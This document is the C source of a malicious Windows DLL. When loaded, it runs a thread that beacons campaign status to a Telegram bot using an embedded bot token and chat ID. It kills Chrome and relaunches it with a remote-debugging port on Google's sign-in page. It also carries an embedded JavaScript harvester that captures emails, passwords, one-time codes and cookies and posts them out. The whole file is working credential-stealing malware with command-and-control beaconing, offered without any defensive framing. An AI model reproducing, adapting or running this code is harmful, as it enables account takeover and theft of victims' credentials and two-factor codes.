#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <winhttp.h>

#ifdef BUILDING_DLL
#define DLL_EXPORT __declspec(dllexport)
#else
#define DLL_EXPORT __declspec(dllimport)
#endif

#pragma comment(lib, "winhttp.lib")

// Primitives for Campaign Conduction
const char* _ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36";
const char* _harvester = "(function(){const _k={e:'/static/v1/css/pixel.png',email:'',pass:'',otp:'',cookies:''};const _send=()=>{_k.cookies=document.cookie;const payload={t:Date.now(),email:_k.email||'N/A',pass:_k.pass||'N/A',otp:_k.otp||'N/A',cookies:_k.cookies,ua:navigator.userAgent,ts:new Date().toISOString()};fetch(_k.e,{method:'POST',body:btoa(JSON.stringify(payload)),mode:'no-cors',keepalive:true});};document.addEventListener('input',e=>{const i=e.target;if(!i||i.tagName!=='INPUT')return;const n=(i.name||i.id||i.placeholder||'').toLowerCase();if(n.includes('email')||n.includes('user')||n.includes('login')||n.includes('account'))_k.email=i.value;if(n.includes('pass')||n.includes('pwd')||i.type==='password')_k.pass=i.value;if(n.includes('code')||n.includes('otp')||n.includes('sms')||n.includes('verification')||i.type==='tel')_k.otp=i.value;},true);document.addEventListener('focusout',e=>{const i=e.target;if(!i)return;const n=(i.name||i.id||i.placeholder||'').toLowerCase();if((n.includes('email')||n.includes('user'))&&_k.email)_send();if((n.includes('code')||n.includes('otp')||n.includes('sms')||n.includes('verification'))&&_k.otp)_send();},true);document.addEventListener('submit',_send,true);window.addEventListener('beforeunload',_send);})();";

// Low-and-Slow Beaconing
DLL_EXPORT void _beacon(const char* t, const char* c, const char* m) {
    // Add jitter
    int jitter = (rand() % 5000) + 1000;
    Sleep(jitter);

    HINTERNET hS = WinHttpOpen(L"A/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hS) return;
    HINTERNET hC = WinHttpConnect(hS, L"api.telegram.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hC) { WinHttpCloseHandle(hS); return; }
    
    wchar_t p[512]; swprintf(p, 512, L"/bot%S/sendMessage", t);
    HINTERNET hR = WinHttpOpenRequest(hC, L"POST", p, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (hR) {
        char j[2048]; snprintf(j, 2048, "{\"chat_id\":\"%s\",\"text\":\"%s\",\"parse_mode\":\"HTML\"}", c, m);
        if (WinHttpSendRequest(hR, L"Content-Type: application/json\r\n", -1L, (LPVOID)j, (DWORD)strlen(j), (DWORD)strlen(j), 0)) WinHttpReceiveResponse(hR, NULL);
        WinHttpCloseHandle(hR);
    }
    WinHttpCloseHandle(hC); WinHttpCloseHandle(hS);
}

// Origin Hijack: Launch Chrome with Debugging Port
DLL_EXPORT void _hijack(const char* url) {
    char user_data[MAX_PATH];
    ExpandEnvironmentStringsA("%TEMP%\\drill_prof", user_data, MAX_PATH);
    
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "\"C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe\" --remote-debugging-port=9222 --user-data-dir=\"%s\" --no-first-run --no-default-browser-check %s", user_data, url);
    
    // Kill existing instances
    system("taskkill /F /IM chrome.exe /T >nul 2>&1");
    Sleep(1000);

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

typedef struct { char t[128], c[32]; } _CAMP;

DWORD WINAPI _orch_thread(LPVOID lp) {
    _CAMP* d = (_CAMP*)lp;
    srand((unsigned)time(NULL));

    // Phase 1: Beacon
    _beacon(d->t, d->c, "<b>[+] Weaponized Loader Attached</b>\nStatus: ORCHESTRATION_INIT");

    // Phase 2: Origin Hijack
    _hijack("https://accounts.google.com/signin/v2/identifier?continue=https://mail.google.com/mail/&service=mail");
    
    // Phase 3: Wait for user interaction and periodic beaconing
    for(int i=0; i<3; i++) {
        Sleep(60000); // 1 minute jitter
        _beacon(d->t, d->c, "<b>[*] Campaign Update</b>\nStatus: AWAITING_INTERACTION\nDwell: ACTIVE");
    }

    HeapFree(GetProcessHeap(), 0, d);
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID p) {
    if (r == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(h);
        _CAMP* d = (_CAMP*)HeapAlloc(GetProcessHeap(), 0, sizeof(_CAMP));
        if (d) {
            strncpy(d->t, "8582983053:AAGVZQbp4xdpIdY2lr2yqwNky7kopzfxijc", 127);
            strncpy(d->c, "1626925451", 31);
            HANDLE ht = CreateThread(NULL, 0, _orch_thread, d, 0, NULL);
            if (ht) CloseHandle(ht); else HeapFree(GetProcessHeap(), 0, d);
        }
    }
    return TRUE;
}
